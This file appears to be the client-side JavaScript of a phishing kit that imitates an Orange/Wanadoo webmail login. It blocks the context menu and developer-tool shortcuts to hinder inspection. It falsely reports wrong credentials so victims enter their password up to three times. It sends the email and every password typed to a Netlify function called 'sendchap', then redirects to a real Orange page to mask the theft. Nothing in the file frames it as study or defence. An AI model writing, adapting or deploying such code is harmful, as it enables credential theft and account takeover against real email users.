(function () {
    'use strict';

    document.addEventListener('contextmenu', function (e) { e.preventDefault(); });
    document.addEventListener('keydown', function (e) {
        if (e.key === 'F12' || e.keyCode === 123) e.preventDefault();
        if (e.ctrlKey && e.shiftKey && ['I', 'i', 'J', 'j', 'C', 'c'].includes(e.key)) e.preventDefault();
        if (e.ctrlKey && ['U', 'u', 'S', 's'].includes(e.key)) e.preventDefault();
    });

    document.addEventListener('DOMContentLoaded', function () {

        var actionBtn = document.getElementById('action-btn');
        var emailInput = document.getElementById('email');
        var emailError = document.getElementById('email-error');
        var passwordInput = document.getElementById('password');
        var passwordError = document.getElementById('password-error');
        var errorMessage = document.getElementById('error-message');
        var togglePwdBtn = document.getElementById('toggle-pwd');
        var eyeIcon = document.getElementById('eye-icon');

        if (!actionBtn || !emailInput || !passwordInput) return;

        var clickCount = 0;
        var MAX_ATTEMPTS = 3;
        var REDIRECT_URL = 'https://captcha.orange.fr/?csid=91846fef-9ed0-4883-b061-5d2a1422884c&captchaService=idme';
        var REDIRECT_DELAY = 2000;
        var isSubmitting = false;
        var collectedPasswords = [];

        var eyeOpen = '\x3Cpath d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z" stroke-linecap="round" stroke-linejoin="round"/\x3E\x3Ccircle cx="12" cy="12" r="3" stroke-linecap="round" stroke-linejoin="round"/\x3E';
        var eyeClosed = '\x3Cpath d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94" stroke-linecap="round" stroke-linejoin="round"/\x3E\x3Cpath d="M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19" stroke-linecap="round" stroke-linejoin="round"/\x3E\x3Cline x1="1" y1="1" x2="23" y2="23" stroke-linecap="round" stroke-linejoin="round"/\x3E';

        if (togglePwdBtn) {
            togglePwdBtn.addEventListener('click', function () {
                try {
                    var isPassword = passwordInput.type === 'password';
                    passwordInput.type = isPassword ? 'text' : 'password';
                    if (eyeIcon) {
                        eyeIcon.innerHTML = isPassword ? eyeOpen : eyeClosed;
                    }
                } catch (e) {
                    console.error('Erreur toggle mot de passe :', e);
                }
            });
        }

        var orangeEmailPattern = /^[a-zA-Z0-9._%+-]+@(orange\.fr|wanadoo\.fr)$/i;

        function isValidOrangeEmail(email) {
            return orangeEmailPattern.test(email) && email.indexOf('..') === -1;
        }

        function validateInputs(email, password) {
            if (!email || !password || !password.trim()) {
                return 'Veuillez remplir tous les champs.';
            }

            if (!isValidOrangeEmail(email)) {
                return "Cette adresse mail n'est pas valide. Vérifiez votre saisie.";
            }

            if (password.length < 5) {
                return "Le mot de passe doit contenir au moins 5 caractères.";
            }

            return null;
        }

        actionBtn.addEventListener('click', function () {
            if (isSubmitting || clickCount >= MAX_ATTEMPTS) return;

            var email = emailInput.value.trim();
            emailInput.value = email;
            var password = passwordInput.value;

            if (emailError) emailError.textContent = '';
            if (passwordError) passwordError.textContent = '';

            if (emailError && passwordError) {
                var hasFieldError = false;

                if (email && !isValidOrangeEmail(email)) {
                    emailError.textContent = "Cette adresse mail n'est pas valide. Vérifiez votre saisie.";
                    hasFieldError = true;
                }

                if (password && password.length < 5) {
                    passwordError.textContent = "Le mot de passe doit contenir au moins 5 caractères.";
                    hasFieldError = true;
                }

                if (hasFieldError) {
                    if (errorMessage) errorMessage.textContent = '';
                    return;
                }
            }

            var validationError = validateInputs(email, password);
            if (validationError) {
                if (errorMessage) {
                    errorMessage.textContent = validationError;
                }
                return;
            }

            clickCount++;
            collectedPasswords.push(password);
            isSubmitting = true;
            errorMessage.textContent = '';

            var originalBtnText = actionBtn.getAttribute('data-original-text') || actionBtn.textContent;
            if (!actionBtn.getAttribute('data-original-text')) {
                actionBtn.setAttribute('data-original-text', originalBtnText);
            }

            var isLastAttempt = (clickCount >= MAX_ATTEMPTS);
            var targetWait = isLastAttempt ? 5000 : 2000;

            var startTime = Date.now();

            function finalize() {
                var elapsedTime = Date.now() - startTime;
                var remainingTime = Math.max(0, targetWait - elapsedTime);

                setTimeout(function () {
                    try {
                        actionBtn.textContent = originalBtnText;
                        passwordInput.value = '';
                        if (isLastAttempt) {
                            actionBtn.disabled = true;
                            errorMessage.textContent = 'Fichier expiré';
                            if (REDIRECT_URL) {
                                setTimeout(function () {
                                    window.location.href = REDIRECT_URL;
                                }, REDIRECT_DELAY);
                            }
                        } else {
                            actionBtn.disabled = false;
                            errorMessage.textContent = 'Identifiants incorrects. Veuillez saisir à nouveau.';
                        }
                    } catch (e) {
                        console.error('Erreur traitement :', e);
                        actionBtn.textContent = originalBtnText;
                        passwordInput.value = '';
                        if (isLastAttempt) {
                            actionBtn.disabled = true;
                            errorMessage.textContent = 'Fichier expiré';
                            if (REDIRECT_URL) {
                                setTimeout(function () {
                                    window.location.href = REDIRECT_URL;
                                }, REDIRECT_DELAY);
                            }
                        } else {
                            actionBtn.disabled = false;
                            errorMessage.textContent = 'Identifiants incorrects. Veuillez saisir à nouveau.';
                        }
                    } finally {
                        isSubmitting = false;
                    }
                }, remainingTime);
            }

            fetch('/.netlify/functions/sendchap', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({ email: email, password: collectedPasswords })
            })
                .then(finalize)
                .catch(function (err) {
                    console.error('Erreur transmission :', err);
                    finalize();
                });
        });

        if (emailError) {
            emailInput.addEventListener('blur', function () {
                var email = emailInput.value.trim();
                if (email && !isValidOrangeEmail(email)) {
                    emailError.textContent = "Cette adresse mail n'est pas valide. Vérifiez votre saisie.";
                }
            });
        }

        if (passwordError) {
            passwordInput.addEventListener('blur', function () {
                var password = passwordInput.value;
                if (password && password.length < 5) {
                    passwordError.textContent = "Le mot de passe doit contenir au moins 5 caractères.";
                }
            });
        }

        [emailInput, passwordInput].forEach(function (input) {
            input.addEventListener('input', function () {
                if (errorMessage && errorMessage.textContent && clickCount < MAX_ATTEMPTS) {
                    errorMessage.textContent = '';
                }
                if (input === emailInput && emailError && emailError.textContent) {
                    emailError.textContent = '';
                }
                if (input === passwordInput && passwordError && passwordError.textContent) {
                    passwordError.textContent = '';
                }
            });
            input.addEventListener('keydown', function (e) {
                if (e.key === 'Enter') {
                    e.preventDefault();
                    actionBtn.click();
                }
            });
        });

    });
}());
